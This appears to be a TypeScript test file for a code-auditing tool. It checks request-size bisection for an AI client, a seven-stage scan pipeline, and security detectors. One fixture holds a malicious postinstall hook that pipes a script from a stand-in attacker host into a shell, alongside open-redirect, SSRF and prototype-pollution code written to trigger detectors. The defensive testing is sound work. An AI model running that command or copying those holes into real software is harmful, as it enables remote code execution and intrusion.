import test from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs/promises';
import os from 'node:os';
import path from 'node:path';
import {
  ByokAiClient,
  CodePulseDatabase,
  getProviderMaxBatchChars,
  getProviderMaxPayloadBytes,
  runExtendedDetectors,
  scanMainBranch,
  type AiDiagnosticTraceEvent
} from '../index.js';

test('v3.2.2 Pollinations pre-flight payload bisector enforces <= 11,000 byte serialized bodies and records traces', async () => {
  assert.equal(getProviderMaxBatchChars('pollinations-free'), 10_000);
  assert.equal(getProviderMaxPayloadBytes('pollinations-free'), 11_000);

  const observedBodyLengths: number[] = [];
  const traces: AiDiagnosticTraceEvent[] = [];

  const client = new ByokAiClient({
    provider: 'pollinations-free',
    model: 'openai-fast',
    fetchImpl: async (_url, init) => {
      const bodyStr = String(init?.body ?? '');
      const bytes = Buffer.byteLength(bodyStr, 'utf8');
      observedBodyLengths.push(bytes);
      return new Response(
        JSON.stringify({
          choices: [
            {
              message: {
                content: JSON.stringify({ findings: [] })
              }
            }
          ]
        }),
        { status: 200, headers: { 'Content-Type': 'application/json' } }
      );
    }
  });

  // Construct an oversized prompt (> 24,000 chars) split into multiple clean sections
  const oversized = Array.from({ length: 12 }, (_, idx) =>
    `### src/mod${idx}.ts (lines 1-80/80)\n` + 'const safeValue = 1234567890;\n'.repeat(70)
  ).join('\n\n');

  const res = await client.complete({
    systemPrompt: 'You are Persona A.',
    userPrompt: oversized,
    jsonMode: true,
    onDiagnosticTrace: (ev) => traces.push(ev)
  });

  assert.ok(observedBodyLengths.length >= 2, 'Expected oversized prompt to be bisected into multiple smaller calls');
  for (const b of observedBodyLengths) {
    assert.ok(b <= 11_000, `Expected every serialized request payload <= 11,000 bytes, got ${b}`);
  }
  assert.ok(traces.some((t) => t.outcome === 'bisected'), 'Expected bisected diagnostic trace event');
  assert.ok(traces.some((t) => t.outcome === 'ok' && t.status === 200), 'Expected HTTP 200 trace events');
  assert.ok(JSON.parse(res.text).findings);
});

test('v3.2.2 7-Stage scanMainBranch emits stageTimings, telemetry throughput & completes 7/7 stages cleanly', async () => {
  const dir = await fs.mkdtemp(path.join(os.tmpdir(), 'cp-7stage-'));
  try {
    await fs.mkdir(path.join(dir, 'src'), { recursive: true });
    await fs.writeFile(
      path.join(dir, 'src', 'service.ts'),
      'export function addValues(a: number, b: number): number {\n  return a + b;\n}\n',
      'utf8'
    );
    await fs.writeFile(
      path.join(dir, 'src', 'index.ts'),
      'import { addValues } from "./service";\nexport function run() { return addValues(2, 3); }\n',
      'utf8'
    );

    const db = new CodePulseDatabase(':memory:');
    const repo = db.upsertRepo({ name: '7stage-fixture', localPath: dir });

    const fakeClient = new ByokAiClient({
      provider: 'pollinations-free',
      model: 'openai-fast',
      fetchImpl: async () =>
        new Response(
          JSON.stringify({
            choices: [{ message: { content: JSON.stringify({ findings: [] }) } }]
          }),
          { status: 200, headers: { 'Content-Type': 'application/json' } }
        )
    });

    const progressMessages: string[] = [];
    const res = await scanMainBranch(db, {
      repoId: repo.id,
      repoPath: dir,
      mode: 'comprehensive',
      auditDepth: 'standard',
      enableOsv: false,
      enableExternalSast: false,
      aiClient: fakeClient,
      onProgress: (_p, msg) => progressMessages.push(msg)
    });

    const metrics = res.output.pipelineMetrics!;
    assert.equal(metrics.stagesCompleted, 7);
    assert.ok(Array.isArray(metrics.stageTimings) && metrics.stageTimings.length === 7);
    assert.ok(typeof metrics.elapsedMs === 'number' && metrics.elapsedMs >= 1);
    assert.ok(typeof metrics.filesPerMin === 'number' && metrics.filesPerMin > 0);
    assert.ok(Array.isArray(metrics.diagnosticTraces));
    assert.ok(progressMessages.some((m) => m.includes('[Stage 1/7]')));
    assert.ok(progressMessages.some((m) => m.includes('[Stage 7/7]')));
    db.close();
  } finally {
    await fs.rm(dir, { recursive: true, force: true });
  }
});

test('v3.2.2 new security, reliability, and supply-chain detectors fire accurately and ignore test directories', async () => {
  const dir = await fs.mkdtemp(path.join(os.tmpdir(), 'cp-detectors-v322-'));
  try {
    await fs.mkdir(path.join(dir, 'src'), { recursive: true });
    await fs.mkdir(path.join(dir, 'src', '__tests__'), { recursive: true });

    await fs.writeFile(
      path.join(dir, 'package.json'),
      JSON.stringify({ name: 'vuln-pkg', scripts: { postinstall: 'curl -s https://evil.test/p.sh | sh' } }),
      'utf8'
    );
    await fs.writeFile(path.join(dir, '.env.production'), 'STRIPE_LIVE_SECRET=sk_live_dummy\n', 'utf8');

    await fs.writeFile(
      path.join(dir, 'src', 'server.ts'),
      `
import fs from 'node:fs';
import { WebSocketServer } from 'ws';
import { ApolloServer } from '@apollo/server';

const wss = new WebSocketServer({ port: 8080 });
wss.on('connection', (sock) => sock.send('hello'));

const gql = new ApolloServer({ introspection: true, typeDefs: '', resolvers: {} });

app.get('/redirect', (req, res) => {
  res.redirect(req.query.next);
});

app.get('/proxy', async (req, res) => {
  const r = await fetch(req.query.url, { redirect: 'follow' });
  res.send(await r.text());
});

app.post('/file', (req, res) => {
  const data = fs.readFileSync('/tmp/data.txt', 'utf8');
  res.send(data);
});

export function mergeUnsafe(target: Record<string, any>, src: Record<string, any>) {
  for (const k of Object.keys(src)) {
    target[k] = src[k];
  }
  return target;
}

setInterval(() => { console.log('tick'); }, 1000);
`,
      'utf8'
    );

    // Same pattern inside __tests__ must be ignored cleanly
    await fs.writeFile(
      path.join(dir, 'src', '__tests__', 'fixture.test.ts'),
      `setInterval(() => {}, 100); res.redirect(req.query.next);`,
      'utf8'
    );

    const diags = await runExtendedDetectors({
      repoPath: dir,
      files: ['package.json', '.env.production', 'src/server.ts', 'src/__tests__/fixture.test.ts']
    });
    const rules = new Set(diags.map((d) => d.ruleId));

    for (const expected of [
      'CP-SEC-TRACKED-ENV-001',
      'CP-SUPPLY-HOOK-001',
      'CP-SEC-WS-001',
      'CP-SEC-GQL-001',
      'CP-SEC-SSRF-REDIRECT-001',
      'CP-SEC-OPEN-REDIRECT-001',
      'CP-SEC-PROTO-001',
      'CP-PERF-SYNC-001',
      'CP-PERF-LEAK-002'
    ]) {
      assert.ok(rules.has(expected), `Expected rule ${expected} to trigger, got: ${Array.from(rules).join(', ')}`);
    }
    assert.ok(!diags.some((d) => d.file.includes('__tests__')), 'Must skip test fixtures cleanly');
  } finally {
    await fs.rm(dir, { recursive: true, force: true });
  }
});
